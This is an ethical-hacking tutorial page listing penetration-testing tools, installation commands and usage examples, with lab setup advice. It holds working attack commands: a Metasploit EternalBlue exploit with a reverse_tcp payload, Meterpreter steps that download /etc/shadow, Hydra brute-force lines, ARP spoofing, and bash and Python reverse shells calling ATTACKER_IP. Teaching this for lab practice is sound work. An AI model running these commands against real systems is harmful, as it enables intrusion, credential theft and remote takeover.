---
title: Toolbox
description: Essential tools for ethical hacking — distributions, reconnaissance, web, exploitation, passwords, network and post-exploitation.
---

## Specialized distributions {#distros}

Offensive security distributions ship with hundreds of preinstalled and preconfigured tools.

| Distribution   | Base    | Highlight                                  | Recommended use                 |
| -------------- | ------- | ------------------------------------------ | ------------------------------- |
| **Kali Linux** | Debian  | Industry standard, 600+ preinstalled tools | Pentest, CTF, training          |
| **Parrot OS**  | Debian  | Lighter than Kali, Home edition available  | Pentest + daily use             |
| **BlackArch**  | Arch    | 2800+ tools, rolling release               | Advanced users                  |
| **CommandoVM** | Windows | Pentest-oriented Windows VM (Mandiant)     | Testing on Windows environments |

> **Tip**: Start with **Kali Linux** in a VM. It is the standard and most tutorials use it.

## Reconnaissance {#recon}

| Tool             | Description                                  | Installation                    | Example                                      |
| ---------------- | -------------------------------------------- | ------------------------------- | -------------------------------------------- |
| **Nmap**         | Port and service scanner                     | `sudo apt install nmap`         | `nmap -sV -p- 192.168.1.10`                  |
| **Shodan**       | Search engine for exposed services           | `pip install shodan`            | `shodan host 93.184.216.34`                  |
| **theHarvester** | Email and subdomain collection               | `sudo apt install theharvester` | `theHarvester -d example.com -b google`      |
| **Maltego**      | Relationship visualization (graphical OSINT) | Preinstalled on Kali            | Graphical interface, entities and transforms |
| **Amass**        | Advanced subdomain enumeration               | `sudo apt install amass`        | `amass enum -d example.com`                  |
| **Recon-ng**     | Modular reconnaissance framework             | `sudo apt install recon-ng`     | `recon-ng` then `marketplace search`         |
| **dnsenum**      | DNS enumeration                              | `sudo apt install dnsenum`      | `dnsenum example.com`                        |

For reconnaissance techniques in detail, see the [Reconnaissance documentation](/en/help/hacking/reconnaissance).

## Web tools {#web}

| Tool           | Description                           | Installation                               | Example                                      |
| -------------- | ------------------------------------- | ------------------------------------------ | -------------------------------------------- |
| **Burp Suite** | Interception proxy and web scanner    | [portswigger.net](https://portswigger.net) | Configure the browser proxy → 127.0.0.1:8080 |
| **OWASP ZAP**  | Open source alternative to Burp Suite | `sudo apt install zaproxy`                 | `zaproxy`                                    |
| **Nikto**      | Web vulnerability scanner             | `sudo apt install nikto`                   | `nikto -h http://192.168.1.10`               |
| **Gobuster**   | Directory and file brute forcing      | `sudo apt install gobuster`                | `gobuster dir -u http://target -w wordlist`  |
| **ffuf**       | Fast, flexible web fuzzer             | `sudo apt install ffuf`                    | `ffuf -u http://target/FUZZ -w wordlist`     |
| **SQLMap**     | SQL injection automation              | `sudo apt install sqlmap`                  | `sqlmap -u "http://target?id=1" --dbs`       |
| **WPScan**     | WordPress-specific scanner            | `sudo apt install wpscan`                  | `wpscan --url http://target --enumerate u`   |

### Burp Suite: Community vs Professional

| Feature             | Community (free) | Professional (paid) |
| ------------------- | ---------------- | ------------------- |
| Interception proxy  | Yes              | Yes                 |
| Repeater / Intruder | Yes (limited)    | Yes (full)          |
| Automated scanner   | No               | Yes                 |
| Brute force speed   | Limited          | Unlimited           |
| Extensions (BApps)  | Yes              | Yes                 |

For web vulnerabilities in detail, see the [Web vulnerabilities documentation](/en/help/hacking/web).

## Exploitation {#exploitation}

### Metasploit Framework {#metasploit}

**Metasploit** is the most widely used exploitation framework. It contains thousands of exploits, payloads and auxiliary modules.

```bash
# Start the Metasploit console
msfconsole

# Search for an exploit
msf6 > search eternalblue
msf6 > search type:exploit platform:linux apache

# Select an exploit
msf6 > use exploit/windows/smb/ms17_010_eternalblue

# Show options
msf6 exploit(ms17_010_eternalblue) > show options

# Set target and payload options
msf6 exploit(ms17_010_eternalblue) > set RHOSTS 192.168.1.10
msf6 exploit(ms17_010_eternalblue) > set LHOST 192.168.1.50
msf6 exploit(ms17_010_eternalblue) > set PAYLOAD windows/x64/meterpreter/reverse_tcp

# Launch the exploit
msf6 exploit(ms17_010_eternalblue) > exploit
```

### Essential Meterpreter commands

```bash
# System information
meterpreter > sysinfo

# Get current user
meterpreter > getuid

# Attempt privilege escalation
meterpreter > getsystem

# List processes
meterpreter > ps

# Upload / download files
meterpreter > upload /tmp/linpeas.sh /tmp/
meterpreter > download /etc/shadow /tmp/

# Open a system shell
meterpreter > shell

# Pivot to another network
meterpreter > run autoroute -s 10.0.0.0/24
```

### SearchSploit {#searchsploit}

**SearchSploit** searches for exploits in the local (offline) ExploitDB database.

```bash
# Search for exploits by keyword
searchsploit apache 2.4
searchsploit openssh 8.9

# Show exploit details
searchsploit -x 12345

# Copy an exploit to the current directory
searchsploit -m 12345
```

## Passwords {#passwords}

| Tool                | Attack type            | Installation                    | Example                                        |
| ------------------- | ---------------------- | ------------------------------- | ---------------------------------------------- |
| **Hashcat**         | Offline cracking (GPU) | `sudo apt install hashcat`      | `hashcat -m 0 -a 0 hash.txt rockyou.txt`       |
| **John the Ripper** | Offline cracking       | `sudo apt install john`         | `john hash.txt --wordlist=rockyou.txt`         |
| **Hydra**           | Online brute force     | `sudo apt install hydra`        | `hydra -l admin -P wordlist.txt ssh://target`  |
| **CrackMapExec**    | Network brute force    | `sudo apt install crackmapexec` | `crackmapexec smb target -u user -p wordlist`  |
| **Medusa**          | Online brute force     | `sudo apt install medusa`       | `medusa -h target -u admin -P wordlist -M ssh` |

### Hydra: online brute force

```bash
# Brute force SSH login
hydra -l admin -P /usr/share/wordlists/rockyou.txt ssh://192.168.1.10

# Brute force web login form (POST)
hydra -l admin -P /usr/share/wordlists/rockyou.txt 192.168.1.10 http-post-form \
  "/login:username=^USER^&password=^PASS^:Invalid credentials"

# Brute force FTP
hydra -L users.txt -P /usr/share/wordlists/rockyou.txt ftp://192.168.1.10

# Brute force with specific port
hydra -l root -P wordlist.txt -s 2222 ssh://192.168.1.10
```

For hash cracking in detail, see the [Hash cracking documentation](/en/help/hacking/hashing) and [Bruteforce](/en/help/hacking/bruteforce).

## Network {#network}

| Tool            | Description                                 | Installation                          | Example                                        |
| --------------- | ------------------------------------------- | ------------------------------------- | ---------------------------------------------- |
| **Wireshark**   | Graphical packet analyzer                   | `sudo apt install wireshark`          | `wireshark` or `tshark -i eth0`                |
| **tcpdump**     | Command-line packet capture                 | `sudo apt install tcpdump`            | `sudo tcpdump -i eth0 port 80 -w capture.pcap` |
| **Ettercap**    | ARP spoofing and MITM                       | `sudo apt install ettercap-text-only` | `sudo ettercap -T -M arp /target// /gateway//` |
| **Bettercap**   | Modern MITM framework                       | `sudo apt install bettercap`          | `sudo bettercap -iface eth0`                   |
| **Responder**   | LLMNR/NBT-NS poisoning                      | `sudo apt install responder`          | `sudo responder -I eth0 -rdw`                  |
| **Netcat (nc)** | Versatile network tool ("Swiss Army knife") | Preinstalled                          | `nc -lvnp 4444` (listener)                     |

For network attacks in detail, see the [Network attacks documentation](/en/help/hacking/network).

## Post-exploitation {#postexploit}

| Tool          | Description                   | Installation / Download                | Example                                   |
| ------------- | ----------------------------- | -------------------------------------- | ----------------------------------------- |
| **LinPEAS**   | Automated Linux enumeration   | `curl -L .../linpeas.sh -o linpeas.sh` | `./linpeas.sh`                            |
| **WinPEAS**   | Automated Windows enumeration | Download from GitHub                   | `winPEASany.exe`                          |
| **pspy**      | Process monitor without root  | Download from GitHub                   | `./pspy64`                                |
| **Chisel**    | TCP tunneling/pivoting        | Download from GitHub                   | Server: `chisel server -p 8000 --reverse` |
| **Ligolo-ng** | Advanced tunneling            | Download from GitHub                   | Modern alternative to Chisel              |

For privilege escalation, see the [Privilege escalation documentation](/en/help/hacking/privesc).

## Reverse shells {#reverseshells}

Reverse shells provide interactive access after exploitation. The target connects back to the attacker (bypassing inbound firewalls).

```bash
# Listener on attacker machine
nc -lvnp 4444

# Bash reverse shell (on target)
bash -i >& /dev/tcp/ATTACKER_IP/4444 0>&1

# Python reverse shell (on target)
python3 -c 'import socket,subprocess,os;s=socket.socket();s.connect(("ATTACKER_IP",4444));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(["/bin/sh","-i"])'

# Upgrade to interactive TTY (after getting a reverse shell)
python3 -c 'import pty; pty.spawn("/bin/bash")'
# Then press Ctrl+Z and type:
stty raw -echo; fg
export TERM=xterm
```

> **Reference**: [revshells.com](https://www.revshells.com/) generates reverse shells in every language.

## Setting up a lab {#lab}

### Recommended environment

```
┌──────────────────────────────────────────────────────┐
│                Host machine (your PC)                │
│                                                      │
│   ┌───────────────┐               ┌──────────────┐   │
│   │  Kali Linux   │  <─────────>  │    Target    │   │
│   │  (attacker)   │     NAT or    │  vulnerable  │   │
│   └───────────────┘   Host only   └──────────────┘   │
│                                                      │
│   Hypervisor: VirtualBox / VMware                    │
└──────────────────────────────────────────────────────┘
```

### Step-by-step installation

```bash
# 1. Install VirtualBox
sudo apt install virtualbox

# 2. Download Kali Linux VM
# https://www.kali.org/get-kali/#kali-virtual-machines

# 3. Download a vulnerable VM for practice
# - Metasploitable 2/3: intentionally vulnerable Linux
# - DVWA: Damn Vulnerable Web Application
# - VulnHub: hundreds of vulnerable VMs

# 4. Network configuration
# Set both VMs to "Host-only" or "Internal Network"
# This isolates the lab from your real network
```

### Vulnerable VMs for practice

| VM                   | Difficulty   | Content                                           |
| -------------------- | ------------ | ------------------------------------------------- |
| **Metasploitable 2** | Beginner     | Vulnerable services, classic exploitation         |
| **DVWA**             | Beginner     | Web application with configurable vulnerabilities |
| **Mr. Robot**        | Intermediate | CTF based on the TV series                        |
| **Kioptrix**         | Beginner     | Series of VMs of increasing difficulty            |
| **HackTheBox**       | All levels   | Online machines, active community                 |

> **Important**: Always use an isolated network (Host-only) for vulnerable VMs. Never expose them on a network connected to the Internet.

## Going further {#next}

- [Introduction to ethical hacking](/en/help/hacking/introduction) — legal framework and methodology
- [Reconnaissance](/en/help/hacking/reconnaissance) — start gathering information
- [Scanning and enumeration](/en/help/hacking/scanning) — discover exposed services
